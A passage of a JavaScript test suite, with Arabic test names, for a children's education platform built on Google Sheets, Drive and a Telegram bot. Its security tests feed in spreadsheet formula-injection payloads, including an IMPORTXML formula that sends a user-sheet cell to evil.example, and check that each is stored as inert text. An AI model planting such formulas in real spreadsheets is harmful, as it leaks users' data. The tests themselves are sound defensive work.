  t.sheets.Lectures.appendRow(['L9', 'C2', 'فصل آخر', '2026-11-01', 'f9', 1, 'draft', '', 'X', 'x', '']);
  assert.strictEqual(t.call('addLectureImage', { lecture_id: 'L9', file_id: 'f' }, tok.teacher).error, 'المحاضرة غير موجودة');
});

test('تعديل اسم الطفل وصورته الرمزية', () => {
  const { t, tok } = journeySetup();
  assert.ok(t.call('updateStudent', { user_id: 'S1', name: 'يوسف أحمد', avatar: '🚀' }, tok.teacher).ok);
  const u = t.g.rows_('Users').find(x => x.user_id === 'S1');
  assert.strictEqual(u.name, 'يوسف أحمد'); assert.strictEqual(u.avatar, '🚀');
  // الشكل يتحفظ كامل: أيقونة باسمها الطويل، وإيموجي مركّب، ونص عادي يرجع للنجمة
  const av = (v) => { t.call('updateStudent', { user_id: 'S1', avatar: v }, tok.teacher); return t.g.rows_('Users').find(x => x.user_id === 'S1').avatar; };
  assert.strictEqual(av('3d:sparkles'), '3d:sparkles'); assert.strictEqual(av('3d:glowing-star'), '3d:glowing-star');
  assert.strictEqual(av('🕊️'), '🕊️'); assert.strictEqual(av('👨‍👩‍👧‍👦'), '👨‍👩‍👧‍👦'); assert.strictEqual(av('🎀'), '🎀');
  assert.strictEqual(av('hello'), '🌟'); assert.strictEqual(av('<img>'), '🌟'); assert.strictEqual(av('3d:../x'), '🌟');
  assert.strictEqual(t.call('updateStudent', { user_id: 'T1', name: 'x' }, tok.teacher).error, 'الطالب غير موجود', 'cannot rename staff');
  assert.strictEqual(t.call('updateStudent', { user_id: 'S1', name: ' ' }, tok.teacher).error, 'اكتبي اسم الطفل');
});

test('البوت: كود الفصل لم يعد يربط الحساب (ثغرة)، والربط من الموقع بضغطة Start', () => {
  const { t, tok, send, last, buttons } = botSetup();
  send(77, '/start SERAH1');
  assert.ok(!t.g.rows_('Users').some(u => String(u.telegram_id) === '77'), 'class code must not link');
  assert.deepStrictEqual(buttons(77), ['الفصل الأول']);
  const url = t.call('tgLinkToken', {}, tok.teacher).data.url;
  assert.match(url, /^https:\/\/t\.me\/Serah_2026_bot\?start=[a-f0-9]{24}$/);
  send(77, '/start ' + url.split('=')[1]);
  assert.strictEqual(String(t.g.rows_('Users').find(u => u.user_id === 'T2').telegram_id), '77');
  assert.match(last(77).text, /أهلًا وسهلًا بكِ أ. معلمة ثانية/);
  // الرمز لمرة واحدة
  send(78, '/start ' + url.split('=')[1]);
  assert.ok(!t.g.rows_('Users').some(u => String(u.telegram_id) === '78'));
  assert.ok(!t.call('tgLinkToken', {}, tok.student).ok, 'students cannot link');
});

test('البوت: الربط بالأزرار — الفصل ثم الاسم ثم الرمز بلوحة أرقام تُحذف أرقامها، ومنع التخمين', () => {
  const { t, send, last, buttons, B } = botSetup();
  send(55, 'مرحبا');
  assert.deepStrictEqual(buttons(55), ['الفصل الأول']);
  send(55, 'الفصل الأول');
  assert.deepStrictEqual(buttons(55).sort(), ['المعلمة', 'معلمة ثانية'].sort());
  send(55, 'المعلمة');
  assert.ok(buttons(55).includes('5') && buttons(55).includes(B.OK));
  for (const d of '000000') send(55, d);
  const deleted = t.tg.filter(x => x.method === 'deleteMessage' && x.chat_id === 55).length;
  assert.strictEqual(deleted, 6, 'every digit deleted from chat');
  assert.match([...t.tg].reverse().find(x => x.method === 'editMessageText').text, /●●●●●●/);
  send(55, B.OK);
  assert.match(last(55).text, /الرمز غير صحيح/);
  for (const d of '482615') send(55, d);
  send(55, B.OK);
  assert.strictEqual(String(t.g.rows_('Users').find(u => u.user_id === 'T1').telegram_id), '55');
  assert.ok(buttons(55).includes(B.NEW) && buttons(55).includes(B.JOURNEY), 'admin menu');
});

test('البوت: محاضرة كاملة بالأزرار — صوت، نبي، عنوان مقترح، صور، ملخص، إرسال، وإشعار الأدمن', () => {
  const { t, tok, send, last, buttons, B } = botSetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  send(1, '/start ' + t.call('tgLinkToken', {}, tok.admin).data.url.split('=')[1]);   // الأدمن للإشعار
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]); // المعلمة
  send(2, B.NEW);
  assert.deepStrictEqual(buttons(2), [B.CANCEL]);
  send(2, { voice: { file_id: 'v1', duration: 600, file_size: 1000 } });
  assert.deepStrictEqual(buttons(2), ['آدم', 'نوح', 'يوسف', B.OTHER, B.CANCEL]);
  send(2, 'نوح');
  assert.match(last(2).text, /«قصة سيدنا نوح عليه السلام»/);
  send(2, B.USE);
  send(2, { photo: [{ file_id: 'p-small' }, { file_id: 'p1' }] });
  send(2, { photo: [{ file_id: 'p2' }] });
  send(2, B.DONE_IMG);
  assert.match(last(2).text, /العنوان: قصة سيدنا نوح عليه السلام\nعن: نوح\nالصور: 2\nالمدة: 10 دقيقة/);
  send(2, B.SEND);
  const l = t.g.rows_('Lectures').find(x => x.title === 'قصة سيدنا نوح عليه السلام');
  assert.ok(l && l.status === 'draft' && l.prophet_id === 'noah' && l.created_by === 'T2' && l.class_id === 'C1');
  assert.strictEqual(t.g.rows_('LectureImages').filter(i => i.lecture_id === l.lecture_id).length, 2);
  const note = last(1);
  assert.match(note.text, /محاضرة جديدة بانتظار مراجعتكِ الكريمة/);
  // بدون SITE_ORIGIN: الدومين الخاص من الجذر
  assert.strictEqual(note.reply_markup.inline_keyboard[0][0].url, 'https://imuntaha.com/teacher/lectures/');
  assert.ok(buttons(2).includes(B.NEW), 'back to main menu');
  send(2, B.MINE);
  assert.match(last(2).text, /📝 مسودة — قصة سيدنا نوح عليه السلام/);
});

test('البوت: «موضوع آخر» بعنوان مكتوب، والإلغاء يحذف صور المحاضرة غير المرسلة', () => {
  const { t, tok, send, last, B } = botSetup();
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  send(2, { audio: { file_id: 'a1', duration: 60 } });
  send(2, B.OTHER);
  send(2, 'أذكار الصباح');
  send(2, { photo: [{ file_id: 'p1' }] });
  const before = t.g.rows_('LectureImages').length;
  send(2, B.CANCEL);
  assert.match(last(2).text, /تم الإلغاء/);
  assert.strictEqual(t.g.rows_('LectureImages').length, before - 1, 'orphan image removed');
  assert.ok(!t.g.rows_('Lectures').some(l => l.title === 'أذكار الصباح'));
  // ملف أكبر من 20 ميجا → رابط صفحة الرفع
  send(2, { voice: { file_id: 'big', file_size: 30 * 1024 * 1024 } });
  assert.match(last(2).text, /teacher\/login\/\?next=upload/);
});

test('البوت: الأدمن ترفع محتوى صفحة النبي (صوت، صورة، يوتيوب، نص) غير معتمد', () => {
  const { t, tok, send, last, buttons, B } = botSetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  send(1, '/start ' + t.call('tgLinkToken', {}, tok.admin).data.url.split('=')[1]);
  send(1, B.JOURNEY);
  assert.deepStrictEqual(buttons(1), ['آدم', 'نوح', 'يوسف', B.CANCEL]);
  send(1, 'يوسف');
  send(1, { voice: { file_id: 'v', duration: 5 } });
  send(1, { photo: [{ file_id: 'p' }], caption: 'رؤيا يوسف' });
  send(1, 'شاهدوا https://youtu.be/dQw4w9WgXcQ');
  send(1, 'قصة جميلة عن الصبر');
  send(1, B.DONE);
  assert.match(last(1).text, /حُفظ 4 عنصر/);
  const items = t.call('prophet', { id: 'yusuf', preview: true }, tok.admin).data.items;
  assert.deepStrictEqual(items.map(i => i.kind), ['audio', 'image', 'youtube', 'text']);
  assert.strictEqual(items[2].url, 'dQw4w9WgXcQ');
  assert.ok(items.every(i => !i.approved));
  assert.strictEqual(t.call('prophet', { id: 'yusuf' }, tok.student).data.items.length, 0);
  // المعلمة العادية لا ترى زر محتوى الرحلة ولا تصل له
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  assert.ok(!buttons(2).includes(B.JOURNEY));
  send(2, B.JOURNEY);
  assert.match(last(2).text, /تفضّلي بالاختيار من الأزرار/);
});

// ===== إصلاحات بعد تجربة م. أحمد =====
test('إدارة المعلمات: الأدمن تضيف وتعدّل وتعطّل وتحذف معلمات فصلها فقط', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  const add = t.call('addTeacher', { name: 'د. سارة', pin: '135790', role: 'admin' }, tok.admin);
  assert.ok(add.ok, JSON.stringify(add));
  const sara = t.g.rows_('Users').find(u => u.user_id === add.data.user_id);
  assert.strictEqual(sara.role, 'teacher', 'admin cannot create admins'); assert.strictEqual(sara.class_id, 'C1');
  assert.ok(t.login({ name: 'د. سارة', pin: '135790' }));
  assert.strictEqual(t.call('addTeacher', { name: 'د. سارة', pin: '135790' }, tok.admin).error, 'يوجد حساب بنفس الاسم، اختاري اسمًا آخر');
  assert.strictEqual(t.call('addTeacher', { name: 'أ. منى', pin: '123' }, tok.admin).error, 'رمز المعلمة 6 أرقام على الأقل');
  const list = t.call('staff', {}, tok.admin).data;
  assert.ok(list.some(u => u.name === 'د. سارة') && list.every(u => u.class_id === 'C1'));
  assert.ok(t.call('updateTeacher', { user_id: sara.user_id, name: 'د. سارة علي', pin: '246802' }, tok.admin).ok);
  assert.ok(t.login({ name: 'د. سارة علي', pin: '246802' }));
  assert.ok(t.call('updateTeacher', { user_id: sara.user_id, active: false }, tok.admin).ok);
  assert.ok(!t.call('login', { name: 'د. سارة علي', pin: '246802' }).ok, 'inactive cannot log in');
  assert.strictEqual(t.call('updateTeacher', { user_id: sara.user_id, role: 'admin' }, tok.admin).error, 'تغيير الدور للمطوّر فقط');
  assert.strictEqual(t.call('updateTeacher', { user_id: 'T1', name: 'x' }, tok.admin).error, 'لا يمكن تنفيذ هذا على حسابك');
  assert.ok(!t.call('addTeacher', { name: 'x', pin: '123456' }, tok.teacher).ok, 'teacher cannot add');
  assert.ok(t.call('deleteTeacher', { user_id: sara.user_id }, tok.admin).ok);
  assert.ok(!t.g.rows_('Users').some(u => u.user_id === sara.user_id));
});

test('إدارة المعلمات: المطوّر يدير الأدمن ويغيّر الأدوار، والأدمن لا تلمس أدمن أخرى', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  const id = t.call('addTeacher', { name: 'أ. هدى', pin: '111222', role: 'admin', class_id: 'C1' }, tok.superadmin).data.user_id;
  assert.strictEqual(t.g.rows_('Users').find(u => u.user_id === id).role, 'admin');
  assert.strictEqual(t.call('updateTeacher', { user_id: id, active: false }, tok.admin).error, 'ليس لديك صلاحية على هذا الحساب');
  assert.strictEqual(t.call('deleteTeacher', { user_id: id }, tok.admin).error, 'ليس لديك صلاحية على هذا الحساب');
  assert.ok(t.call('updateTeacher', { user_id: id, role: 'teacher' }, tok.superadmin).ok);
  assert.ok(t.call('updateTeacher', { user_id: id, active: false }, tok.admin).ok, 'now a teacher in her class');
  assert.ok(t.call('staff', {}, tok.superadmin).ok);
  assert.ok(!t.call('addTeacher', { name: 'y', pin: '123456' }, t.call('viewAs', { user_id: 'T1' }, tok.superadmin).data.token).ok, 'view-as cannot write');
});

test('الرفع من الموقع: Origin لدرايف هو أصل الصفحة بدون /Serah حتى لا يرفض المتصفح الرفع', () => {
  const { t, tok } = journeySetup();
  t.props.SITE_ORIGIN = 'https://mrvoroo.github.io/Serah';
  const origin = () => t.fetches.filter(f => /upload\/drive/.test(f.url)).pop().opts.headers.Origin;
  assert.ok(t.call('startUpload', { name: 'a.jpg', mime: 'image/jpeg', kind: 'image', origin: 'https://mrvoroo.github.io' }, tok.admin).ok);
  assert.strictEqual(origin(), 'https://mrvoroo.github.io');
  t.call('startUpload', { name: 'a.jpg', kind: 'image', origin: 'http://localhost:3123' }, tok.admin);
  assert.strictEqual(origin(), 'http://localhost:3123');
  t.call('startUpload', { name: 'a.jpg', kind: 'image', origin: 'https://evil.example' }, tok.admin);
  assert.strictEqual(origin(), 'https://mrvoroo.github.io', 'unknown origins fall back to the site');
  t.call('startUpload', { name: 'a.jpg', kind: 'image' }, tok.admin);
  assert.strictEqual(origin(), 'https://mrvoroo.github.io');
});

test('البوت: الرسالة الصوتية (Ogg) تُحفظ WebM ليشغّلها آيفون، والصور image/jpeg', () => {
  const { t, tok, send, B } = botSetup();
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  send(2, { voice: { file_id: 'v1', duration: 30 } });
  assert.strictEqual(t.saved.at(-1).type, 'audio/webm');
  assert.match(t.saved.at(-1).name, /\.webm$/);
  assert.ok(t.saved.at(-1).size > 30000, 'whole recording kept');
  send(2, 'نوح'); send(2, B.USE);
  send(2, { photo: [{ file_id: 'p1' }] });
  assert.strictEqual(t.saved.at(-1).type, 'image/jpeg');
});

test('البوت: زر «القائمة» بالأوامر، والأوامر تعمل مثل الأزرار، ورابط المراجعة صحيح مع SITE_ORIGIN بمسار', () => {
  const { t, tok, send, last, buttons, B } = botSetup();
  t.props.SITE_ORIGIN = 'https://mrvoroo.github.io/Serah';
  send(1, '/start ' + t.call('tgLinkToken', {}, tok.admin).data.url.split('=')[1]);
  assert.ok(t.tg.some(x => x.method === 'setMyCommands' && x.commands.some(c => c.command === 'new')));
  assert.ok(t.tg.some(x => x.method === 'setChatMenuButton'));
  send(1, '/menu');
  assert.ok(buttons(1).includes(B.NEW), 'menu shows the buttons again');
  send(1, '/new');
  assert.match(last(1).text, /تفضّلي بإرسال تسجيل المحاضرة/);
  send(1, '/cancel');
  assert.match(last(1).text, /تم الإلغاء/);
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  send(2, { voice: { file_id: 'v', duration: 60 } }); send(2, 'نوح'); send(2, B.USE); send(2, B.NO_IMG); send(2, B.SEND);
  assert.strictEqual(last(1).reply_markup.inline_keyboard[0][0].url, 'https://mrvoroo.github.io/Serah/teacher/lectures/');
});

// يقرأ ملف WebM: يتأكد من الترويسة، الترميز، المدة، وعدد الحزم = حزم Ogg
function readWebm(u8) {
  const out = { ids: [], blocks: 0 };
  const vint = (i) => { let len = 1, m = 0x80; while (!(u8[i] & m)) { m >>= 1; len++; } let v = u8[i] & (m - 1); for (let k = 1; k < len; k++) v = v * 256 + u8[i + k]; return [v, len]; };
  const id = (i) => { let len = 1, m = 0x80; while (!(u8[i] & m)) { m >>= 1; len++; } let v = 0; for (let k = 0; k < len; k++) v = v * 256 + u8[i + k]; return [v, len]; };
  const MASTER = new Set([0x18538067, 0x1654AE6B, 0xAE, 0xE1, 0x1C53BB6B, 0xBB, 0xB7, 0x1F43B675, 0x1549A966, 0x1A45DFA3]);
  const walk = (start, end) => {
    let i = start;
    while (i < end) {
      const [eid, il] = id(i); const [size, sl] = vint(i + il); const body = i + il + sl;
      out.ids.push(eid);
      if (eid === 0x86) out.codec = Buffer.from(u8.subarray(body, body + size)).toString();
      if (eid === 0x4489) out.duration = new DataView(u8.buffer, u8.byteOffset + body, 8).getFloat64(0);
      if (eid === 0xA3) out.blocks++;
      if (MASTER.has(eid)) walk(body, body + size);
      i = body + size;
    }
    if (i !== end) throw new Error('bad element sizes');
  };
  walk(0, u8.length);
  return out;
}

test('تحويل Ogg/Opus إلى WebM/Opus: ملف سليم بنفس الصوت والمدة', () => {
  const t = boot();
  const webm = t.g.oggOpusToWebm_(new Uint8Array(VOICE));
  const w = readWebm(webm);
  assert.strictEqual(w.ids[0], 0x1A45DFA3, 'EBML header');
  assert.strictEqual(w.codec, 'A_OPUS');
  assert.ok(Math.abs(w.duration - 3000) < 60, 'duration ~3s: ' + w.duration);
  assert.ok(w.ids.includes(0x1C53BB6B), 'has cues for seeking');
  assert.ok(w.blocks > 100, 'all opus packets: ' + w.blocks);
  assert.throws(() => t.g.oggOpusToWebm_(new Uint8Array([1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28])), /ليس ملف Ogg/);
});

test('مفتاح تشغيل الصوت يصل للمستخدم المسجل فقط', () => {
  const { t, tok } = journeySetup();
  t.props.DRIVE_API_KEY = 'AIza-test';
  assert.strictEqual(t.call('config', {}, tok.student).data.driveKey, 'AIza-test');
  assert.ok(!t.call('config', {}).ok, 'needs login');
});

test('التشغيل المضمون: الخلفية ترسل التسجيل على أجزاء، ويتجمّع مطابقًا للملف تمامًا', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  const r = t.call('audioChunk', { id: 'f1', start: 0 }, tok.teacher);
  assert.ok(r.ok, JSON.stringify(r).slice(0, 200));
  assert.strictEqual(r.data.total, VOICE.length);
  assert.strictEqual(r.data.type, 'audio/webm');
  assert.ok(Buffer.from(r.data.data, 'base64').equals(VOICE), 'bytes identical');
  const mid = t.call('audioChunk', { id: 'f1', start: 1000 }, tok.teacher).data;
  assert.ok(Buffer.from(mid.data, 'base64').equals(VOICE.subarray(1000)), 'range from offset');
  assert.strictEqual(t.call('audioChunk', { id: 'f1', start: VOICE.length }, tok.teacher).data.data, '', 'past the end');
});

test('التشغيل المضمون: لا يقرأ إلا ملفات المنصة المسموحة (لا ملفات درايف عشوائية)', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  assert.strictEqual(t.call('audioChunk', { id: 'some-private-drive-file' }, tok.admin).error, 'التسجيل غير متاح');
  assert.strictEqual(t.call('audioChunk', { id: 'f1' }, tok.student).error, 'التسجيل غير متاح', 'kids: drafts are hidden');
  t.call('setLectureStatus', { lecture_id: 'L1', status: 'published' }, tok.admin);
  assert.ok(t.call('audioChunk', { id: 'f1' }, tok.student).ok, 'kids hear published lectures');
  t.sheets.Lectures.appendRow(['L9', 'C2', 'فصل آخر', '2026-11-01', 'f9', 1, 'published', '', 'X', 'x', '']);
  assert.strictEqual(t.call('audioChunk', { id: 'f9' }, tok.student).error, 'التسجيل غير متاح', 'other class');
  assert.ok(!t.call('audioChunk', { id: 'f1' }).ok, 'needs login');
  // صوت صفحة النبي: المعتمد فقط للأطفال
  t.call('seedProphets', { list: SEED }, tok.admin);
  const c = t.call('saveContent', { prophet_id: 'noah', kind: 'audio', file_id: 'pa1' }, tok.admin).data;
  assert.strictEqual(t.call('audioChunk', { id: 'pa1' }, tok.student).error, 'التسجيل غير متاح');
  t.call('setContentFlags', { item_id: c, approved: true }, tok.admin);
  assert.ok(t.call('audioChunk', { id: 'pa1' }, tok.student).ok);
});

test('فحص الصوت للمطوّر فقط', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  assert.ok(!t.call('audioCheck', {}, tok.admin).ok);
  const r = t.call('audioCheck', {}, tok.superadmin);
  assert.ok(r.ok && Array.isArray(r.data), JSON.stringify(r).slice(0, 200));
});

test('الحساب الموقوف أو المحذوف يخرج فورًا حتى لو معه جلسة مفتوحة، وتغيير الدور يسري فورًا', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  assert.ok(t.call('addStudent', { name: 'علي', pin: '1234' }, tok.teacher).ok, 'works before');
  t.call('updateTeacher', { user_id: 'T2', active: false }, tok.admin);
  const r = t.call('addStudent', { name: 'عمر', pin: '1234' }, tok.teacher);
  assert.match(r.error, /الحساب موقوف/, 'old session rejected at once');
  assert.ok(!t.call('students', {}, tok.teacher).ok, 'reads rejected too');
  assert.ok(!t.call('login', { name: 'معلمة ثانية', pin: '222222' }).ok, 'cannot log in again');
  t.call('updateTeacher', { user_id: 'T2', active: true }, tok.admin);
  assert.ok(t.call('students', {}, tok.teacher).ok, 'back after re-activation');
  // تغيير الدور: معلمة صارت أدمن → صلاحيات الأدمن بنفس الجلسة
  assert.ok(!t.call('auditLog', {}, tok.teacher).ok);
  t.call('updateTeacher', { user_id: 'T2', role: 'admin' }, tok.superadmin);
  assert.ok(t.call('auditLog', {}, tok.teacher).ok, 'new role applies immediately');
  // الحذف
  t.call('deleteTeacher', { user_id: 'T2' }, tok.superadmin);
  assert.match(t.call('students', {}, tok.teacher).error, /الحساب موقوف/);
  // الطفل المحذوف من الفصل يخرج كذلك
  t.call('removeStudent', { user_id: 'S1' }, tok.admin);
  assert.match(t.call('lectures', {}, tok.student).error, /الحساب موقوف/);
});

// ===== فحص أمني (security-auditor) =====
// لا توجد خلية نصية تبدأ بـ = + - @ (تُنفَّذ كصيغة في Google Sheets) — المحمية تبدأ بـ '
function noFormulas(t) {
  for (const [name, sh] of Object.entries(t.sheets)) sh._data.forEach((r, i) => r.forEach(v => {
    if (typeof v === 'string' && /^[=+\-@\t\r]/.test(v)) throw new Error(`formula cell in ${name} row ${i + 1}: ${v}`);
  }));
}

test('أمن: حقن الصيغ في Google Sheets — كل حقل يكتبه المستخدم يُخزَّن نصًا', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  const F = '=IMPORTXML("https://evil.example/?"&Users!F2,"//a")';
  assert.ok(t.call('suggest', { text: F }, tok.student).ok);
  assert.ok(t.call('addStudent', { name: '+HYPERLINK("https://evil.example","x")', pin: '1234', city: '@SUM(1)', avatar: '-1+2' }, tok.teacher).ok);
  assert.ok(t.call('updateStudent', { user_id: 'S1', name: '=1+1' }, tok.teacher).ok);
  assert.ok(t.call('updateLecture', { lecture_id: 'L1', title: '=A1', notes: '-cmd' }, tok.teacher).ok);
  t.call('seedProphets', { list: SEED }, tok.admin);
  assert.ok(t.call('saveContent', { prophet_id: 'noah', kind: 'text', title: '@x', body: F }, tok.admin).ok);
  assert.ok(t.call('saveProphet', { prophet_id: 'adam', name: '=آدم', text: F }, tok.admin).ok);
  t.call('login', { name: F, pin: '000000' }); // بدون دخول
  noFormulas(t);
  const s = t.sheets.Suggestions._data.at(-1);
  assert.ok(s.includes("'" + F), 'stored as text with quote prefix');
});

test('أمن: البوت — نص المعلمة (عنوان/محتوى) لا يُكتب كصيغة', () => {
  const { t, tok, send, B } = botSetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  send(2, { voice: { file_id: 'v1', duration: 60 } }); send(2, B.OTHER); send(2, '=IMAGE("https://evil.example/x")');
  send(2, B.NO_IMG); send(2, B.SEND);
  send(1, '/start ' + t.call('tgLinkToken', {}, tok.admin).data.url.split('=')[1]);
  send(1, B.JOURNEY); send(1, 'نوح'); send(1, '+WEBSERVICE("https://evil.example")');
  noFormulas(t);
});

test('أمن: لا يمكن ربط محاضرة/صورة/محتوى بملف درايف خارج مجلدات المنصة (ولا مشاركته للعامة)', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  const SHEET = '1rSVqAiyoQKLvlOYMCXaTYHR_7q3HSz2RHwFN2zwHjPU';
  const r = t.call('createLecture', { title: 'x', audio_file_id: SHEET }, tok.teacher);
  assert.ok(!r.ok, 'database sheet must not become a lecture');
  assert.ok(!t.shared.includes(SHEET), 'database sheet must never be shared publicly');
  assert.ok(!t.call('addLectureImage', { lecture_id: 'L1', file_id: 'ext-private' }, tok.teacher).ok);
  t.call('seedProphets', { list: SEED }, tok.admin);
  assert.ok(!t.call('saveContent', { prophet_id: 'noah', kind: 'image', file_id: 'ext-private' }, tok.admin).ok);
  assert.ok(!t.call('saveContent', { prophet_id: 'noah', kind: 'audio', file_id: 'ext-private' }, tok.admin).ok);
  assert.ok(!t.shared.some(id => /^ext/.test(id)), 'no foreign file shared');
  assert.ok(!t.g.rows_('Lectures').some(l => l.audio_file_id === SHEET));
  // وبالتالي audioChunk لا يقرأ ملفات خاصة بصلاحية صاحب الدرايف
  assert.strictEqual(t.call('audioChunk', { id: SHEET }, tok.teacher).error, 'التسجيل غير متاح');
  // ملف رُفع للمنصة يعمل
  const ok = t.call('createLecture', { title: 'محاضرة', audio_file_id: 'up-audio-1', duration_sec: 60 }, tok.teacher);
  assert.ok(ok.ok, JSON.stringify(ok));
  assert.ok(!t.call('createLecture', { title: '', audio_file_id: 'up-audio-2' }, tok.teacher).ok, 'title required');
});

test('أمن: الأدمن لا تنشر/تخفي محاضرة فصل آخر (IDOR في setLectureStatus)', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  t.sheets.Lectures.appendRow(['L9', 'C2', 'فصل آخر', '2026-11-01', 'f9', 1, 'draft', '', 'X', 'x', '']);
  assert.ok(!t.call('setLectureStatus', { lecture_id: 'L9', status: 'published' }, tok.admin).ok);
  assert.strictEqual(t.g.rows_('Lectures').find(l => l.lecture_id === 'L9').status, 'draft');
  assert.ok(t.call('setLectureStatus', { lecture_id: 'L9', status: 'published' }, tok.superadmin).ok, 'developer can');
});

test('أمن: الحضور لمحاضرة منشورة في فصل الطفل فقط (لا نقاط لا نهائية بمعرّفات وهمية)', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  for (let i = 0; i < 5; i++) t.call('markAttendance', { lecture_id: 'fake' + i }, tok.student);
  assert.ok(!t.call('markAttendance', { lecture_id: 'L1' }, tok.student).ok, 'draft lecture');
  t.sheets.Lectures.appendRow(['L9', 'C2', 'فصل آخر', '2026-11-01', 'f9', 1, 'published', '', 'X', 'x', '']);
  assert.ok(!t.call('markAttendance', { lecture_id: 'L9' }, tok.student).ok, 'other class');
  assert.strictEqual(t.g.rows_('Points').length, 0, 'no points for fake/draft/foreign lectures');
  t.call('setLectureStatus', { lecture_id: 'L1', status: 'published' }, tok.admin);
  assert.ok(t.call('markAttendance', { lecture_id: 'L1' }, tok.student).ok);
  assert.ok(t.call('markAttendance', { lecture_id: 'L1' }, tok.student).ok);
  assert.strictEqual(t.call('me', {}, tok.student).data.points, 10);
});

test('أمن: تغيير الرمز يُنهي كل الجلسات القديمة، وchangeMyPin يرجع جلسة جديدة', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  assert.ok(t.call('students', {}, tok.teacher).ok);
  assert.ok(t.call('setUserPin', { user_id: 'T2', pin: '777777' }, tok.superadmin).ok);
  assert.match(t.call('students', {}, tok.teacher).error, /جلسة/, 'stolen/old session revoked');
  const fresh = t.login({ name: 'معلمة ثانية', pin: '777777' });
  assert.strictEqual(t.call('changeMyPin', { oldPin: '777777', newPin: '1234' }, fresh).error, 'الرمز الجديد 6 أرقام على الأقل');
  const r = t.call('changeMyPin', { oldPin: '777777', newPin: '888888' }, fresh);
  assert.ok(r.ok && r.data.token, JSON.stringify(r));
  assert.match(t.call('students', {}, fresh).error, /جلسة/);
  assert.ok(t.call('students', {}, r.data.token).ok, 'new token works');
  // الطفل كذلك
  t.call('setStudentPin', { user_id: 'S1', pin: '9999' }, tok.admin);
  assert.match(t.call('lectures', {}, tok.student).error, /جلسة/);
});

test('أمن: توكن «عرض كـ» يسقط لو المطوّر نفسه أُوقف', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  const imp = t.call('viewAs', { user_id: 'T1' }, tok.superadmin).data.token;
  assert.ok(t.call('students', {}, imp).ok);
  const head = t.sheets.Users._data[0], row = t.sheets.Users._data.find(r => r[1] === 'superadmin');
  row[head.indexOf('active')] = false;
  assert.match(t.call('students', {}, imp).error, /جلسة/);
});

test('أمن: حسابات المعلمات لا تدخل بالمعرّف (عداد تخمين ثانٍ)، والأسماء الوهمية لا تكبّر LoginAttempts', () => {
  const { t } = journeySetup();
  t.call('ping');
  assert.ok(!t.call('login', { user_id: 'T1', pin: '482615' }).ok, 'staff log in by name only');
  const before = t.sheets.LoginAttempts._data.length;
  for (let i = 0; i < 30; i++) t.call('login', { name: 'nobody' + i, pin: '000000' });
  for (let i = 0; i < 30; i++) t.call('login', { user_id: 'Ux' + i, pin: '0000' });
  assert.strictEqual(t.sheets.LoginAttempts._data.length, before, 'no rows for unknown accounts');
  assert.ok(t.slept() > 0, 'slowed down instead');
});

test('أمن: الأدمن ترى سجل عمليات فصلها فقط، والمعلمة ترى اقتراحات فصلها فقط', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  t.sheets.Classes.appendRow(['C2', 'الفصل الثاني', 'X2', 'OTHER2', 'x']);
  t.sheets.Users.appendRow(['X2', 'admin', 'أدمن ثانية', 'C2', '', t.g.hashPin_('333333'), '', '', '', true, 'x']);
  t.sheets.Users.appendRow(['K2', 'student', 'سرّ', 'C2', '', t.g.hashPin_('4444'), '', '', '', true, 'x']);
  const x2 = t.login({ name: 'أدمن ثانية', pin: '333333' });
  assert.ok(t.call('addStudent', { name: 'طفل الفصل الثاني', pin: '5555' }, x2).ok);
  t.call('addStudent', { name: 'علي', pin: '4444' }, tok.admin);
  const log = t.call('auditLog', {}, tok.admin).data;
  assert.ok(log.some(a => a.user_id === 'T1'), 'own class entries visible');
  assert.ok(!JSON.stringify(log).includes('طفل الفصل الثاني'), 'other class hidden');
  assert.ok(JSON.stringify(t.call('auditLog', {}, tok.superadmin).data).includes('طفل الفصل الثاني'), 'developer sees all');
  const k2 = t.login({ user_id: 'K2', pin: '4444' });
  t.call('suggest', { text: 'اقتراح من الفصل الثاني' }, k2);
  t.call('suggest', { text: 'اقتراح من الفصل الأول' }, tok.student);
  const mine = t.call('suggestions', {}, tok.teacher).data.map(s => s.text);
  assert.deepStrictEqual(mine, ['اقتراح من الفصل الأول']);
  assert.strictEqual(t.call('suggestions', {}, tok.superadmin).data.length, 2);
  assert.strictEqual(t.call('dashboard', {}, tok.teacher).data.newSuggestions, 1);
});

test('أمن: حد للطلبات — الاقتراحات وأجزاء الصوت لا تُستنزف بها الحصص', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  let ok = 0;
  for (let i = 0; i < 15; i++) if (t.call('suggest', { text: 'x' + i }, tok.student).ok) ok++;
  assert.strictEqual(ok, 10);
  assert.match(t.call('suggest', { text: 'y' }, tok.student).error, /طلبات كثيرة/);
  let n = 0;
  for (let i = 0; i < 320; i++) if (t.call('audioChunk', { id: 'f1', start: 0 }, tok.teacher).ok) n++;
  assert.strictEqual(n, 300);
});

test('أمن: startUpload يقبل أنواع صوت/صورة فقط', () => {
  const { t, tok } = journeySetup();
  const type = () => t.fetches.filter(f => /upload\/drive/.test(f.url)).pop().opts.headers['X-Upload-Content-Type'];
